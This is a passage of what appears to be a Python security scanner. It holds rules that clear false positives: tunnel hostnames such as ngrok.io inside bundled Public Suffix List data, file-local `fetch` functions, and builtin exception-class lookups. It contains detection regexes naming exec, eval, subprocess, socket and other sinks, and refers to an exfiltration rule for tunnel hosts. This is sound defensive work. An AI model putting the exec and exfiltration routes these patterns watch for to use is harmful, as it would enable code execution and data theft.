# esbuild's CommonJS runtime helper, exactly as it emits it (three lines).
_ESBUILD_CJS_DEF_RE = (
    re.compile(r"^var (?P<n>__commonJS\d*) = \(cb, mod\) => function __require\d*\(\) \{$"),
    re.compile(r"^\s*return mod \|\| \(0, cb\[__getOwnPropNames\d*\(cb\)\[0\]\]\)"
               r"\(\(mod = \{ exports: \{\} \}\)\.exports, mod\), mod\.exports;$"),
    re.compile(r"^\};$"),
)
# The `psl` package's one read of its bundled rules (node_modules/psl/index.js),
# line by line: every rule is mapped to a record used only for suffix matching.
_PSL_MAP_BLOCK_RE = (
    re.compile(r"^\s*internals\.rules = (?P<n>[A-Za-z_$][\w$]*)\(\)\.map\(function\(rule\) \{$"),
    re.compile(r"^\s*return \{$"),
    re.compile(r"^\s*rule,$"),
    re.compile(r"""^\s*suffix: rule\.replace\(/\^\(\\\*\\\.\|\\!\)/, ""\),$"""),
    re.compile(r"^\s*punySuffix: -1,$"),
    re.compile(r"""^\s*wildcard: rule\.charAt\(0\) === "\*",$"""),
    re.compile(r"""^\s*exception: rule\.charAt\(0\) === "!"$"""),
    re.compile(r"^\s*\};$"),
    re.compile(r"^\s*\}\);$"),
)


def _psl_runtime_blanked(lines: list[str], names: set[str], helper: str) -> list[str] | None:
    """A copy of ``lines`` with two exact, known-inert code shapes blanked, or None when
    either is missing: esbuild's ``__commonJS`` runtime helper named ``helper`` (so the
    wrapper call around the rules module is not "a call into the package's own code")
    and psl's ``internals.rules = <name>().map(function(rule) {…})`` block reading the
    holder ``names`` (exactly once). Every other line stays for :func:`_data_holder_safe`."""
    out = list(lines)
    defs = [i for i, ln in enumerate(lines)
            if (dm := _ESBUILD_CJS_DEF_RE[0].match(ln)) and dm.group("n") == helper]
    if len(defs) != 1 or defs[0] + 2 >= len(lines) or not all(
            rx.match(lines[defs[0] + k]) for k, rx in enumerate(_ESBUILD_CJS_DEF_RE)):
        return None
    for k in range(3):
        out[defs[0] + k] = ""
    maps = [i for i, ln in enumerate(lines)
            if (mm := _PSL_MAP_BLOCK_RE[0].match(ln)) and mm.group("n") in names]
    if len(maps) != 1 or maps[0] + len(_PSL_MAP_BLOCK_RE) > len(lines) or not all(
            rx.match(lines[maps[0] + k]) for k, rx in enumerate(_PSL_MAP_BLOCK_RE)):
        return None
    for k in range(len(_PSL_MAP_BLOCK_RE)):
        out[maps[0] + k] = ""
    return out


def _psl_tunnel_root_entry(lines: list[str], idx: int, pattern: re.Pattern[str]) -> bool:
    """Line ``idx`` is a tunnel service's bare ROOT (`"ngrok.io",`, no subdomain) as one
    element of the `psl` package's rules bundled by esbuild (@mastra/core 1.89's
    test-utils/llm-mock.js, 2026-12-11): the run checks of
    :func:`_bundled_domain_list_entry`, a CommonJS data module, and the full holder
    check (:func:`_data_holder_safe`) with exactly two code shapes set aside, esbuild's
    own ``__commonJS`` helper and psl's ``require_rules().map(function(rule) {…})``
    record mapping (:func:`_psl_runtime_blanked`). Any other read of the list keeps
    the critical. Not marked for the tree's text-read restore: the element is a bare
    root that names no tunnel."""
    line = lines[idx]
    if not _TUNNEL_HOST_RE.match(line.strip().rstrip(",").strip().strip("'\"")):
        return False
    return _bundled_domain_list_entry(lines, idx, pattern, psl_runtime=True)


def _bundled_domain_list_entry(lines: list[str], idx: int, pattern: re.Pattern[str],
                               *, psl_runtime: bool = False) -> bool:
    """Line ``idx`` is one bare tunnel-host element (`"ngrok.io",`) of an array literal
    holding at least :data:`_DOMAIN_LIST_MIN_ELEMS` bare-host elements in an unbroken
    run that carries real Public Suffix List markers (:func:`_psl_markers`): the PSL
    bundled into a file that also holds code, where :func:`_domain_list_entry` refuses
    for the file's sinks. Length alone proves nothing (filler costs an attacker
    nothing), and the list's holder must never reach a network call
    (:func:`_value_reaches_network`). Tunnel hosts only (they are PSL entries); a
    shared collector keeps its critical."""
    line = lines[idx]
    if not _BARE_HOST_ELEM_RE.match(line):
        return False
    if not all(_TUNNEL_HOST_RE.match(m.group(0)) for m in pattern.finditer(line)):
        return False
    # The run: lines holding one quoted token and nothing else (a Devanagari IDN entry
    # has combining marks that are not `\w`, so it is no bare host, yet still data).
    a = idx
    while a > 0 and _ONE_TOKEN_ELEM_RE.match(lines[a - 1]):
        a -= 1
    b = idx
    while b + 1 < len(lines) and _ONE_TOKEN_ELEM_RE.match(lines[b + 1]):
        b += 1
    if a == 0 or b + 1 >= len(lines) or b - a + 1 < _DOMAIN_LIST_MIN_ELEMS:
        return False
    hosts = sum(1 for k in range(a, b + 1) if _BARE_HOST_ELEM_RE.match(lines[k]))
    if hosts < max(_DOMAIN_LIST_MIN_ELEMS, _DOMAIN_LIST_MIN_SHARE * (b - a + 1)):
        return False
    if not (lines[a - 1].rstrip().endswith("[")
            and re.match(r"\s*\]", lines[b + 1]) is not None):
        return False
    if not _psl_markers(lines, a, b):
        return False
    # The opener holds one plain holder and the closer nothing but closing brackets:
    # code on either line (`]; return PSL;`, `], Q = PSL;`) would be read by no check.
    if not (_CLEAN_LIST_OPEN_RE.match(lines[a - 1]) and _CLEAN_CLOSE_RE.match(lines[b + 1])):
        return False
    # The list's holder: `const L = [` / `rules: [`, or for a CommonJS data module
    # (`module.exports = [`) the bundler's wrapper (`var require_rules = __commonJS(`)
    # on the line right above, closed right below.
    names = _holder_names(lines[a - 1])
    span_lo = a - 1
    wrapped = False
    if not names and re.search(r"\b(?:module\.)?exports\s*=\s*\[\s*$", lines[a - 1]):
        j = a - 2
        if (j >= 0 and _CJS_WRAPPER_OPEN_RE.match(lines[j]) and b + 2 < len(lines)
                and re.match(r"\s*\}\s*\}\s*\)\s*;?\s*$", lines[b + 2])):
            names = set(_HOLDER_DECL_RE.findall(lines[j])) - _JS_NOT_A_NAME
            span_lo = j
            wrapped = bool(names)
    if psl_runtime:
        # :func:`_psl_tunnel_root_entry`: a CommonJS data module only.
        hm = re.search(r"=\s*(__commonJS\d*)\(", lines[span_lo]) if wrapped else None
        if not hm:
            return False
        blanked = _psl_runtime_blanked(lines, names, hm.group(1))
        if blanked is None:
            return False
        lines = blanked
    return _data_holder_safe(lines, idx, names, (span_lo, b + 1), start=a - 1, wrapped=wrapped)


# Public Suffix List markers: its section comments, an exception rule (`"!www.ck"`),
# or a ccTLD wildcard rule only the PSL carries (`"*.ck"`, `"*.bd"`).
_PSL_SECTION_RE = re.compile(r"===(?:BEGIN|END) (?:ICANN|PRIVATE) DOMAINS===")
_PSL_EXCEPTION_ELEM_RE = re.compile(r"""^\s*(['"])![\w-]+(?:\.[\w-]+)+\1\s*,?\s*$""")
_PSL_WILDCARD_ELEMS = frozenset({
    "*.bd", "*.ck", "*.er", "*.fk", "*.jm", "*.kh", "*.mm", "*.np", "*.pg",
    "*.kawasaki.jp", "*.kitakyushu.jp", "*.kobe.jp", "*.nagoya.jp", "*.sapporo.jp",
    "*.sendai.jp", "*.yokohama.jp"})


def _psl_markers(lines: list[str], a: int, b: int) -> bool:
    """Lines ``a..b`` (an array run) look like the Public Suffix List, not a list
    padded with filler hosts."""
    lo, hi = max(0, a - 3), min(len(lines), b + 2)
    for k in range(lo, hi):
        ln = lines[k]
        if _PSL_SECTION_RE.search(ln) or _PSL_EXCEPTION_ELEM_RE.match(ln):
            return True
        t = ln.strip().rstrip(",").strip("\"'")
        if t in _PSL_WILDCARD_ELEMS:
            return True
    return False


# A bare hostname (or a single label: a TLD such as `'ac'`, an IDN label) as a whole
# string element: `'ngrok.io',` / `"webhook.site"`. No scheme, no path, no port,
# nothing else on the line.
_BARE_HOST_ELEM_RE = re.compile(
    r"""^\s*(?P<q>['"])[*!]?\.?(?:[\w-]+\.)*[\w-]+(?P=q)\s*,?\s*$""")
# A domain-list DATA file (the Public Suffix List compiled into happy-dom's
# lib/cookie/PublicSuffixList.js, 2026-11-10: ngrok.io / ngrok-free.app are PSL
# entries, 24 matches read as critical exfil URLs) has hundreds of these lines and
# little else. Below either floor the file is code that happens to hold hosts.
_DOMAIN_LIST_MIN_ELEMS = 200
_DOMAIN_LIST_MIN_SHARE = 0.9


def _domain_list_entry(lines: list[str], idx: int) -> bool:
    """Line ``idx`` is one bare-hostname element of a domain-list data file: it holds
    nothing but the quoted host, the file has at least :data:`_DOMAIN_LIST_MIN_ELEMS`
    such lines making up :data:`_DOMAIN_LIST_MIN_SHARE` of its non-blank, non-comment
    lines, and no other line of the file (comments included, so nothing hides behind
    one) has a network / exec / navigation sink. A host there is data, never a destination
    the file sends to. A destination the file itself builds (`'https://' + host`) or a
    sink anywhere in it keeps the critical."""
    if not _BARE_HOST_ELEM_RE.match(lines[idx]):
        return False
    key = (id(lines), len(lines), lines[0] if lines else "")
    if _DOMAIN_LIST_CACHE.get("key") != key:
        _DOMAIN_LIST_CACHE.update(key=key, val=_is_domain_list_file(lines))
    return bool(_DOMAIN_LIST_CACHE["val"])


_DOMAIN_LIST_CACHE: dict = {}  # one file at a time: the file-wide check runs once


def _is_domain_list_file(lines: list[str]) -> bool:
    elems = other = 0
    for ln in lines:
        if _BARE_HOST_ELEM_RE.match(ln):
            # Only a quoted host: no sink can sit on it (and `'imagine-proxy.work'`
            # is not the word Proxy).
            elems += 1
            continue
        if _NET_SINK_CALL_RE.search(ln) or _OTHER_SINK_RE.search(ln):
            return False
        if ln.strip() and not _is_line_comment(ln):
            other += 1
    return (elems >= _DOMAIN_LIST_MIN_ELEMS
            and elems >= _DOMAIN_LIST_MIN_SHARE * (elems + other))


# Sinks that are not a plain call: assigning a URL to an element / location, a
# dynamic import, jQuery's ajax, process exec, Python's computed globals.
_OTHER_SINK_RE = re.compile(
    r"\.(?:src|href|action|location)\s*=|\blocation\s*=|\bimport\s*\(|\$\.\w+\s*\(|"
    r"\bjQuery\b|\bexec\w*\s*\(|\bspawn\w*\s*\(|child_process|\bsubprocess\b|"
    r"\bos\.(?:system|popen)|\bsystem\s*\(|\bglobals\s*\(|\bvars\s*\(|\bgetattr\s*\(|"
    r"\beval\s*\(|\bFunction\s*\(|\bsetattr\s*\(|\bReflect\.|\bProxy\b|"
    r"\bnavigator\.|\bWorker\s*\(|\bpostMessage\b|\bsocket\b|\bdgram\b",
    re.IGNORECASE)


def _is_line_comment(line: str) -> bool:
    """A whole-line `//` comment, or a Python / shell `# ` comment (a JS private
    member `#go()` is code)."""
    t = line.lstrip()
    return t.startswith("//") or re.match(r"#(?:\s|!|$)", t) is not None


def _py_local_fetch_only(line: str, file_lang: str | None) -> bool:
    """The exfil rule's ``fetch(`` branch is the JS global ``fetch``. Python has no
    global ``fetch``: there it is a local function or parameter (litellm's
    ``await fetch(include_key)`` reads a config object from a bucket), so a Python line
    whose only hit is ``fetch(`` is not an HTTP POST. ``requests.post`` /
    ``httpx.post`` still fire, and so does a line that carries a URL literal or reads a
    secret (a local ``fetch = lambda u, d: urlopen(u, d)`` called with
    ``password=os.environ[...]``)."""
    return (file_lang == "python" and not _PY_POST_CALL_RE.search(line)
            and not _PY_FETCH_SECRET_RE.search(line))


# `fetch(` on the matched line, and the same call with a plain tag-name literal first.
_JS_FETCH_CALL_RE = re.compile(r"(?<![\w$.])fetch\s*\(")
_JS_FETCH_TAG_CALL_RE = re.compile(r"""(?<![\w$.])fetch\s*\(\s*(['"])[\w:-]+\1\s*[,)]""")
# Names that reach a global, a module or code: none may appear in the helper's body.
_JS_FETCH_BODY_BANNED = frozenset({
    "globalThis", "window", "global", "self", "Reflect", "require", "import", "eval",
    "Function", "XMLHttpRequest", "WebSocket", "EventSource", "Proxy", "fetch",
    "process", "navigator", "constructor", "Worker", "importScripts"})


def _js_toks_closed(text: str):
    """``printed_hint._Toks`` for ``text`` when it tokenizes cleanly, or when the only
    fault is brackets / template substitutions left open at the end (the head window of
    an oversized file: linkedom's 692 KB worker.js). The closers are appended and the
    whole text must then tokenize cleanly; anything else (an unterminated string,
    comment or template, a stray closer) is None."""
    from src.scanner.printed_hint import _Toks
    t = _Toks(text)
    if t.clean:
        return t
    stack: list[str] = []
    for typ, v in zip(t.typ, t.val):
        if typ == "punct" and v in ("(", "[", "{"):
            stack.append(v)
        elif typ == "punct" and v in (")", "]", "}"):
            if not stack or stack[-1] != {")": "(", "]": "[", "}": "{"}[v]:
                return None
            stack.pop()
        elif typ == "tpl_head":
            stack.append("T")
        elif typ == "tpl_tail":
            if not stack or stack[-1] != "T":
                return None
            stack.pop()
    if not stack:
        return None
    closers = "".join({"(": ")", "[": "]", "{": "}", "T": "}`"}[x] for x in reversed(stack))
    t2 = _Toks(text + "\n" + closers)
    return t2 if t2.clean else None


def _js_local_fetch_call(content: str, line: str, m: re.Match[str],
                         file_lang: str | None) -> bool:
    """The "Tool description/prompt built from remote fetch" match on ``line`` calls a
    plain ``fetch`` that is the file's OWN top-level function, not the global one:
    linkedom's RSS parser declares ``function fetch(tagName, where, recurse)`` (an
    element's text) and builds ``const description = fetch("summary", children)``
    (2026-12-11, also bundled into hyperframes). All of these hold, or the critical
    stays:

    * JS / TS, and the matched call is a bare ``fetch(`` (not ``axios.get`` …);
    * the line carries no URL (``://``) and no member ``fetch``, and EVERY ``fetch(``
      on it takes a plain tag-name string literal first (``"summary"``, ``"dc:date"``:
      ``^[\\w:-]+$``), which no network fetch is handed;
    * the file tokenizes cleanly (``printed_hint._Toks``: strings, templates, regexes
      and comments are tokens, so none of them can open or close a block), and declares
      exactly one ``function fetch(`` at bracket depth 0 (module scope: not inside an
      IIFE, a block or a class), and every other mention of the name ``fetch`` is a
      call ``fetch(``: no import, assignment, parameter, destructuring or key;
    * that function's body (its matched ``{ … }``) has no network / exec sink and
      names no global, module loader or code constructor
      (:data:`_JS_FETCH_BODY_BANNED`), so it cannot reach the global ``fetch``."""
    if file_lang not in ("javascript", "typescript"):
        return False
    if not re.search(r"(?<![\w$.])fetch\s*\($", m.group(0)):
        return False
    if "://" in line or re.search(r"[\w$\])]\s*\??\.\s*fetch\b", line):
        return False
    calls = len(_JS_FETCH_CALL_RE.findall(line))
    if not calls or len(_JS_FETCH_TAG_CALL_RE.findall(line)) != calls:
        return False
    t = _js_toks_closed(content)
    if t is None:
        return False
    # Bracket depth before each token.
    depth = [0] * len(t)
    d = 0
    for k in range(len(t)):
        depth[k] = d
        typ, v = t.typ[k], t.val[k]
        if (typ == "punct" and v in ("(", "[", "{")) or typ == "tpl_head":
            d += 1
        elif (typ == "punct" and v in (")", "]", "}")) or typ == "tpl_tail":
            d -= 1
    # Nothing in the file reaches the global fetch some other way: no `x.fetch`, no
    # "fetch" string (a computed key), no computed member of `globalThis` / `window`
    # (`self` and `global` are common parameter names: linkedom's `self[END]`).
    for g in ("globalThis", "window"):
        if any(t.is_p(k + 1, "[", "?.") for k in t.by_val.get(g, [])):
            return False
    if any(t.typ[k] in ("str", "tpl") and content[t.st[k] + 1:t.en[k] - 1] == "fetch"
           for k in range(len(t))):
        return False
    decl = None
    for k in t.by_val.get("fetch", []):
        if t.is_p(k - 1, ".", "?."):
            return False  # `x.fetch`: a fetch the file reaches through an object
        prev = k - 1
        if t.is_p(prev, "*"):
            prev -= 1
        if t.is_id(prev, "function"):
            if decl is not None or depth[k] != 0 or not t.is_p(k + 1, "("):
                return False
            decl = k
            continue
        if not t.is_p(k + 1, "("):
            return False
    if decl is None:
        return False
    close_params = t.match.get(decl + 1)
    if close_params is None or not t.is_p(close_params + 1, "{"):
        return False
    open_body = close_params + 1
    close_body = t.match.get(open_body)
    if close_body is None:
        return False
    if any(t.typ[k] == "id" and t.val[k] in _JS_FETCH_BODY_BANNED
           for k in range(decl + 1, close_body)):
        return False
    body = content[t.st[decl + 1]:t.en[close_body]]
    return not (_NET_SINK_CALL_RE.search(body) or _OTHER_SINK_RE.search(body))


# `base = getattr(__builtins__, 'ConnectionError', OSError)`: a builtin EXCEPTION CLASS
# looked up by name to subclass. Only the assignment form, with a LITERAL key that names
# an exception class and an exception-class default: a computed key (`'ev' + 'al'`, a
# parameter) can name any builtin, so it keeps the critical, unless every value it can
# take is a literal the file spells out (:func:`_builtin_lookup_known_keys`).
_BUILTIN_EXC_NAMES = ("BaseException|Exception|KeyboardInterrupt|SystemExit|GeneratorExit|"
                      "StopIteration|StopAsyncIteration")
_BUILTIN_CLASS_LOOKUP_RE = re.compile(
    r"""^\s*(?P<var>[A-Za-z_]\w*)\s*=\s*getattr\s*\(\s*__builtins__\s*,\s*"""
    r"""(?P<q>['"])(?P<key>[A-Z]\w*(?:Error|Exception|Warning)|""" + _BUILTIN_EXC_NAMES
    + r""")(?P=q)\s*,\s*"""
    r"""(?P<default>[A-Z]\w*(?:Error|Exception|Warning)|""" + _BUILTIN_EXC_NAMES
    + r""")\s*\)\s*(?:#.*)?$"""
)
_CALL_IDENT_RE = re.compile(r"([A-Za-z_][\w.]*)\s*$")


def _exc_class_use(ln: str, start: int, end: int) -> bool:
    """True when the name at ``ln[start:end]`` is used as a class in a type test or an
    ``except`` clause, or as a base in ``type(name, (..., X), ...)``. A call (``X(…)``,
    ``(X)(…)``), an argument to any other call (``map(X, …)``), a rebinding and a
    ``class C(X)`` statement are not."""
    if re.match(r"\s*\)?\s*\(", ln[end:]) or re.match(r"\s*class\s", ln):
        return False
    if re.match(r"\s*except\b", ln):
        return True
    stack: list[int] = []
    for i, ch in enumerate(ln[:start]):
        if ch in "([{":
            stack.append(i)
        elif ch in ")]}" and stack:
            stack.pop()
    if not stack or ln[stack[-1]] != "(":
        return False

    def ident(pos: int) -> str:
        m = _CALL_IDENT_RE.search(ln[:pos])
        return m.group(1) if m else ""
    inner = ident(stack[-1])
    if inner in ("isinstance", "issubclass"):
        return True
    return (inner == "" and len(stack) >= 2 and ln[stack[-2]] == "("
            and ident(stack[-2]) in ("isinstance", "issubclass", "type"))


def _real_builtin_exc(name: str) -> bool:
    """True when ``name`` is a real builtin exception class (``OSError``, ...)."""
    obj = getattr(_builtins_mod, name, None)
    return isinstance(obj, type) and issubclass(obj, BaseException)


# Ways to reach a name or the builtins without writing the name: any of these anywhere in
# the file keeps the critical (``vars()['ba' + 'se']``, a patched ``builtins.OSError``).
_NAME_INDIRECTION_CALLS = frozenset({"vars", "globals", "locals", "setattr", "delattr"})
_NAME_INDIRECTION_MODULES = frozenset({"builtins", "__builtin__", "__main__"})


def _py_bound_names(tree: ast.AST) -> set[str]:
    """Every name the module binds anywhere (assignment, def / class, import, argument,
    ``except ... as``, ``global``, match capture)."""
    out: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Name) and not isinstance(node.ctx, ast.Load):
            out.add(node.id)
        elif isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
            out.add(node.name)
        elif isinstance(node, ast.alias):
            out.add(node.asname or node.name.split(".")[0])
        elif isinstance(node, ast.arg):
            out.add(node.arg)
        elif isinstance(node, ast.ExceptHandler) and node.name:
            out.add(node.name)
        elif isinstance(node, (ast.Global, ast.Nonlocal)):
            out.update(node.names)
        elif isinstance(node, (ast.MatchAs, ast.MatchStar)) and node.name:
            out.add(node.name)
        elif isinstance(node, ast.MatchMapping) and node.rest:
            out.add(node.rest)
    return out


def _py_node_binds(node: ast.AST) -> set[str]:
    """The names ``node`` ITSELF binds (not its children): the per-node part of
    :func:`_py_bound_names`, so a caller can skip one known binding and still see
    every other one."""
    if isinstance(node, ast.Name) and not isinstance(node.ctx, ast.Load):
        return {node.id}
    if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
        return {node.name}
    if isinstance(node, ast.alias):
        return {node.asname or node.name.split(".")[0]}
    if isinstance(node, ast.arg):
        return {node.arg}
    if isinstance(node, ast.ExceptHandler) and node.name:
        return {node.name}
    if isinstance(node, (ast.Global, ast.Nonlocal)):
        return set(node.names)
    if isinstance(node, (ast.MatchAs, ast.MatchStar)) and node.name:
        return {node.name}
    if isinstance(node, ast.MatchMapping) and node.rest:
        return {node.rest}
    return set()


def _py_name_indirection(tree: ast.AST) -> bool:
    """True when the module can reach a name without writing it: ``vars()`` /
    ``globals()`` / ``locals()`` / ``setattr``, a ``__dict__`` or ``sys.modules`` read, or
    an import of ``builtins`` / ``__main__``."""
    for node in ast.walk(tree):
        if isinstance(node, ast.Name) and node.id in _NAME_INDIRECTION_CALLS:
            return True
        if isinstance(node, ast.Attribute) and (
                node.attr == "__dict__"
                or (node.attr == "modules" and isinstance(node.value, ast.Name)
                    and node.value.id == "sys")):
            return True
        if isinstance(node, ast.Import) and any(
                a.name.split(".")[0] in _NAME_INDIRECTION_MODULES for a in node.names):
            return True
        if isinstance(node, ast.ImportFrom) and (
                (node.module or "").split(".")[0] in _NAME_INDIRECTION_MODULES):
            return True
    return False


def _py_logical_lines(text: str) -> list[tuple[int, int]] | None:
    """0-based (first, last) physical-line spans of each logical line (bracket-joined and
    backslash-continued lines join); None when the text does not tokenize."""
    spans: list[tuple[int, int]] = []
    first = None
    try:
        for tok in tokenize.generate_tokens(io.StringIO(text).readline):
            if tok.type in (tokenize.NL, tokenize.COMMENT, tokenize.INDENT,
                            tokenize.DEDENT, tokenize.ENCODING, tokenize.ENDMARKER):
                continue
            if first is None:
                first = tok.start[0] - 1
            if tok.type == tokenize.NEWLINE:
                spans.append((first, tok.end[0] - 1))
                first = None
    except (tokenize.TokenError, IndentationError, SyntaxError):
        return None
    if first is not None:
        spans.append((first, len(text.splitlines()) - 1))
    return spans


# Builtins the lookup shape relies on (the lookup, the class-use tests) and the exec
# builtins: a file that rebinds any of them (assignment, import-as, a parameter, a def)
# keeps the critical, since ``getattr`` / ``isinstance`` there may be anything.
_LOOKUP_SHADOW_NAMES = frozenset({
    "getattr", "isinstance", "issubclass", "type", "__import__", "eval", "exec",
    "compile", "globals", "locals", "vars", "setattr", "delattr", "__build_class__",
    "breakpoint"})


def _builtin_class_lookup(lines: list[str], idx: int) -> bool:
    """True when ``lines[idx]`` binds a builtin exception class looked up on
    ``__builtins__`` and nothing in the file can make it anything else:

    * the key AND the default both name real builtin exception classes
      (``_real_builtin_exc``) that the file never binds (at module level
      ``__builtins__`` is a dict, so ``getattr`` returns the default);
    * the file never rebinds a builtin the shape relies on or an exec builtin
      (``_LOOKUP_SHADOW_NAMES``: ``getattr``, ``isinstance``, ``__import__``, ``eval`` …),
      and has no star import (``_py_bound_names`` records it as ``"*"``; it can bind
      any of those names, the default included, from a file this check does not read);
    * the file never binds ``__builtins__`` (a shadowing class / assignment / import),
      mentions it only on lookup lines, and has no name indirection
      (``_py_name_indirection``: ``vars()``, ``globals()``, ...);
    * EVERY other use of the bound name, on bracket-joined logical lines, treats it as a
      class (``_exc_class_use``). One call, hand-off or subclass statement anywhere
      keeps the critical. A file that does not parse keeps it too."""
    m = _BUILTIN_CLASS_LOOKUP_RE.match(lines[idx])
    if not m or not (_real_builtin_exc(m.group("key"))
                     and _real_builtin_exc(m.group("default"))):
        return False
    text = "\n".join(lines)
    try:
        tree = ast.parse(text)
    except (SyntaxError, ValueError):
        return False
    bound = _py_bound_names(tree)
    if bound & ({m.group("key"), m.group("default"), "__builtins__", "*"}
                 | _LOOKUP_SHADOW_NAMES):
        return False
    if _py_name_indirection(tree):
        return False
    if any("__builtins__" in ln and not _BUILTIN_CLASS_LOOKUP_RE.match(ln)
           for ln in lines):
        return False
    spans = _py_logical_lines(text)
    if spans is None:
        return False
    var = re.compile(r"(?<![\w.])" + re.escape(m.group("var")) + r"\b")
    uses = 0
    for a, b in spans:
        if a <= idx <= b:
            if a != b:
                return False  # the lookup itself must be one physical line
            continue
        ln = " ".join(x.strip() if k else x for k, x in enumerate(lines[a:b + 1]))
        for vm in var.finditer(ln):
            if not _exc_class_use(ln, vm.start(), vm.end()):
                return False
            uses += 1
    return uses > 0


# Builtins that run nothing given to them and reach no name: a fixed list of these
# handed to a restricted evaluator (python-hcl2's safe_eval `_SAFE_BUILTINS`).
_PURE_LOOKUP_BUILTINS = frozenset({
    "abs", "all", "any", "ascii", "bin", "bool", "bytes", "callable", "chr", "dict",
    "divmod", "enumerate", "filter", "float", "format", "frozenset", "hash", "hex",
    "int", "isinstance", "issubclass", "iter", "len", "list", "map", "max", "min",
    "next", "oct", "ord", "pow", "print", "range", "repr", "reversed", "round", "set",
    "slice", "sorted", "str", "sum", "tuple", "type", "zip", "True", "False", "None"})
_EXC_LOOKUP = "Builtin exception class looked up by name"
_FIXED_LOOKUP = "Builtin function looked up from a fixed list of names"


def _str_consts(node: ast.AST) -> set[str] | None:
    """The strings of a literal set / frozenset / tuple / list of string constants
    (``frozenset({...})`` too); None for anything else."""
    if (isinstance(node, ast.Call) and isinstance(node.func, ast.Name)
            and node.func.id in ("frozenset", "set", "tuple") and len(node.args) == 1
            and not node.keywords):
        node = node.args[0]
    if not isinstance(node, (ast.Set, ast.Tuple, ast.List)):
        return None
    out = set()
    for e in node.elts:
        if not (isinstance(e, ast.Constant) and isinstance(e.value, str)):
            return None
        out.add(e.value)
    return out


def _builtin_lookup_known_keys(lines: list[str], idx: int) -> str | None:
    """The ``getattr(__builtins__, key[, default])`` on ``lines[idx]`` can only look up
    names the file spells out, all of them harmless: what to report it as
    (:data:`_EXC_LOOKUP` / :data:`_FIXED_LOOKUP`), or None to keep the critical.

    The key is a Name whose values are known:

    * a parameter of a private module-level function (``_extend_builtin(name, codes)``
      in PyAV's av/error.py, 2026-12-11) that the file only ever calls, from
      module-level statements, each call passing a string literal for it, and that
      the function never rebinds in any form (``_py_bound_names``: a ``match``
      capture, ``except … as`` …); or
    * the target of the ONLY generator of a comprehension over a module-level
      ``frozenset(...)`` / tuple literal of strings bound once, read nowhere else but
      in membership tests (python-hcl2's ``for name in _SAFE_CALLABLE_NAMES``).

    Every value must be a real builtin exception class or in
    :data:`_PURE_LOOKUP_BUILTINS`; a default must be ``None`` or a real builtin
    exception class. As in :func:`_builtin_class_lookup`, the file must not rebind
    ``__builtins__``, ``getattr``, ``frozenset`` or another exec / lookup builtin, has
    no star import, and reaches no name indirectly, except two STORE shapes of PyAV's:
    ``globals()[name] = cls`` keyed by the same parameter inside the function, and,
    after the last call, ``globals()[…] = value`` with a harmless literal key or a
    value only ever bound to a 3-argument ``type(…)``. Other mentions of
    ``__builtins__`` are only ``__builtins__[key]`` and
    ``isinstance(__builtins__, dict)``."""
    if "getattr" not in lines[idx] or "__builtins__" not in lines[idx]:
        return None
    try:
        tree = ast.parse("\n".join(lines))
    except (SyntaxError, ValueError):
        return None
    parent: dict[int, ast.AST] = {}
    for node in ast.walk(tree):
        for ch in ast.iter_child_nodes(node):
            parent[id(ch)] = node
    calls = [n for n in ast.walk(tree)
             if isinstance(n, ast.Call) and isinstance(n.func, ast.Name)
             and n.func.id == "getattr" and n.lineno == idx + 1 and len(n.args) in (2, 3)
             and not n.keywords and isinstance(n.args[0], ast.Name)
             and n.args[0].id == "__builtins__"]
    if len(calls) != 1 or not isinstance(calls[0].args[1], ast.Name):
        return None
    call = calls[0]
    key = call.args[1].id
    if len(call.args) == 3:
        dflt = call.args[2]
        if not ((isinstance(dflt, ast.Constant) and dflt.value is None)
                or (isinstance(dflt, ast.Name) and _real_builtin_exc(dflt.id))):
            return None
    # The enclosing scopes, innermost first.
    chain: list[ast.AST] = []
    p = parent.get(id(call))
    while p is not None:
        chain.append(p)
        p = parent.get(id(p))
    values: set[str] | None = None
    func: ast.FunctionDef | None = None
    for node in chain:
        if isinstance(node, (ast.ListComp, ast.SetComp, ast.DictComp, ast.GeneratorExp)):
            gens = [g for g in node.generators
                    if isinstance(g.target, ast.Name) and g.target.id == key]
            if not gens:
                continue
            # One generator only: a second `for key in …` would rebind the key.
            if len(node.generators) != 1:
                return None
            g = gens[0]
            if g.ifs and any(not isinstance(c, ast.Compare) for c in g.ifs):
                return None
            if not isinstance(g.iter, ast.Name):
                return None
            const = g.iter.id
            binds = [n for n in ast.walk(tree)
                     if isinstance(n, ast.Name) and n.id == const
                     and not isinstance(n.ctx, ast.Load)]
            assigns = [n for n in tree.body if isinstance(n, ast.Assign)
                       and len(n.targets) == 1 and isinstance(n.targets[0], ast.Name)
                       and n.targets[0].id == const]
            if len(binds) != 1 or len(assigns) != 1 or binds[0] is not assigns[0].targets[0]:
                return None
            # No other binding form anywhere in the module, nested defs and classes
            # included: a `match` capture or star, an import alias, `except … as`, a
            # def / class / argument of that name, or a `global` / `nonlocal` of it.
            if any(n is not binds[0] and const in _py_node_binds(n) for n in ast.walk(tree)):
                return None
            # The comprehension is the constant's only read, apart from membership tests
            # (hcl2's `if func.id not in _SAFE_CALLABLE_NAMES`): no alias, no call.
            reads = [n for n in ast.walk(tree)
                     if isinstance(n, ast.Name) and n.id == const
                     and isinstance(n.ctx, ast.Load)]
            for r in reads:
                if r is g.iter:
                    continue
                pc = parent.get(id(r))
                if not (isinstance(pc, ast.Compare) and len(pc.ops) == 1
                        and isinstance(pc.ops[0], (ast.In, ast.NotIn))
                        and pc.comparators[0] is r):
                    return None
            if sum(r is g.iter for r in reads) != 1:
                return None
            # Immutable only: `frozenset(...)` or a tuple literal.
            cv = assigns[0].value
            if not (isinstance(cv, ast.Tuple) or (
                    isinstance(cv, ast.Call) and isinstance(cv.func, ast.Name)
                    and cv.func.id == "frozenset")):
                return None
            values = _str_consts(cv)
            break
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef, ast.Lambda,
                             ast.ClassDef)):
            if not isinstance(node, ast.FunctionDef) or node not in tree.body:
                return None
            func = node
            break
    if values is None and func is not None:
        a = func.args
        if a.vararg or a.kwarg or a.kwonlyargs or a.posonlyargs or a.defaults:
            return None
        params = [x.arg for x in a.args]
        if key not in params or not func.name.startswith("_"):
            return None
        pos = params.index(key)
        # The parameter is never rebound inside the function, in any binding form
        # (assignment, `except … as`, a `match` capture, a nested def or argument …).
        if any(key in _py_bound_names(st) for st in func.body):
            return None
        values = set()
        for n in ast.walk(tree):
